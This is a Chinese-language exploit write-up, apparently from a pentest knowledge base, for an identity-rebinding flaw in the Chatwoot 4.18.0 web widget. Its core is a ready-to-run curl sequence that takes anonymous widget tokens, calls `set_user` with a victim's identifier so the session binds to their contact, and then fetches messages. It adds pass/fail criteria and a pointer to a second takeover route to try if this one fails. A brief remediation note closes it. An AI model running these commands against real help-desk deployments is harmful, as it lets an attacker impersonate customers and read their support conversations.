# Chatwoot 4.18.0 widget set_user 按 identifier 无 HMAC 重绑联系人

## 结论
`PATCH /api/v1/widget/contact/set_user` 在 `hmac_mandatory=false`、请求未带 `identifier_hash`
时不做任何 HMAC / 邮箱校验，直接把**新匿名会话的 contact_inbox 绑到 identifier 对应的既有
contact**。匿名访客只要知道他人 identifier，即可跨会话接管该联系人身份。

## 前置条件
- 目标暴露 Chatwoot widget：`https://<support-host>/widget?website_token=<TOKEN>`。
- `website_token` 公开（前端 SDK 配置或 widget 链接）。
- 知道目标既有联系人的 `identifier`（来源：业务用户 ID、页面 localStorage、预聊天邮箱合并、
  任何接口回显）。邮箱不是必要条件。
- 实例 `hmac_mandatory=false`（未在 /widget/config 中强制），且请求不带 `identifier_hash`。

## 相关源码（v4.18.0, app/controllers/api/v1/widget/contacts_controller.rb）
```ruby
def should_verify_hmac?
  # 关键：blank?(identifier_hash) 且 !hmac_mandatory 时直接返回 false
  return false if params[:identifier_hash].blank? && !@web_widget.hmac_mandatory
  ...
end

def validate_hmac_for_identified_update
  validate_hmac if params[:identifier].present?
end
```
即"带 identifier 也不校验"，配合 `set_user` 的合并逻辑（把当前 contact_inbox 并入
`contact_id = <identifier 对应 contact>`）形成跨会话重绑。

## 复现（curl）
```bash
B=https://<support-host>
T=<WEBSITE_TOKEN>

# 0. widget 存活
curl -s -o /dev/null -w '%{http_code}\n' "$B/widget?website_token=$T"

# 1. 取匿名 token（每次 /widget 都是新会话）
VTOK=$(curl -s "$B/widget?website_token=$T" | grep -o "window.authToken = '[^']*'" | cut -d"'" -f2)

# 2. 受害者侧：给已知 contact 设一个可读回的 identifier，并记下其 contact id
curl -s -X PATCH "$B/api/v1/widget/contact?website_token=$T" \
  -H "X-Auth-Token: $VTOK" -H 'Content-Type: application/json' \
  -d '{"identifier":"<VICTIM_IDENT>"}'
curl -s "$B/api/v1/widget/contact?website_token=$T" -H "X-Auth-Token: $VTOK"
# 期望：identifier=<VICTIM_IDENT>，id=<VICTIM_CONTACT_ID>

# 3. 攻击者侧：全新会话（自身 id 与上不同），执行 set_user 重绑
NEWTOK=$(curl -s "$B/widget?website_token=$T" | grep -o "window.authToken = '[^']*'" | cut -d"'" -f2)
curl -s -X PATCH "$B/api/v1/widget/contact/set_user?website_token=$T" \
  -H "X-Auth-Token: $NEWTOK" -H 'Content-Type: application/json' \
  -d '{"identifier":"<VICTIM_IDENT>"}'
# 命中期望：200 {"id":<VICTIM_CONTACT_ID>,"has_email":false,"has_name":true,...}
#           id 从"本会话新 id"变成受害者 id，且全程无 identifier_hash、无邮箱验证

# 4. 影响确认（能取到即坐实读权限）
curl -s "$B/api/v1/widget/messages?website_token=$T" -H "X-Auth-Token: $NEWTOK"
```

## 判据
- **成立**：步骤 3 的响应 `id` == 步骤 2 的 `id`（受害者），且该请求不含 `identifier_hash`。
- **不成立**：`id` 仍是新会话自身的 id；或返回 401/422/403。
- **边界（本实例实测）**：`PATCH /api/v1/widget/messages/<id>` 读他人消息一律 404
  （`{"error":"Resource could not be found"}`），随机路径 404/3378 —— widget 的会话/消息
  读写仍按 contact_inbox 严格隔离。因此本条是**身份绑定环节的 IDOR**，不等于任意会话消息读取；
  能否读到受害者历史消息取决于绑定后 contact_inbox 是否被并入以及该会话是否归属同一 inbox。

## 与其它 Chatwoot 入口的区别
- 本条：`set_user` + `identifier`，根因是 HMAC 校验被跳过（`hmac_mandatory=false`）。
- 预聊天邮箱合并路径：`PATCH /api/v1/widget/contact` + `email`，根因是邮箱归属不校验。
  两条入口独立，打不动一条时可换另一条（见 kb 条目 `chatwoot-4-18-widget-prekchat-email-merge-contact-takeover`）。

## 处置建议
服务端强制 `hmac_mandatory=true` 并校验 `identifier_hash`（HMAC-SHA256(identifier, inbox_hmac_token)），
或在 set_user 合并前要求邮箱/令牌归属证明。
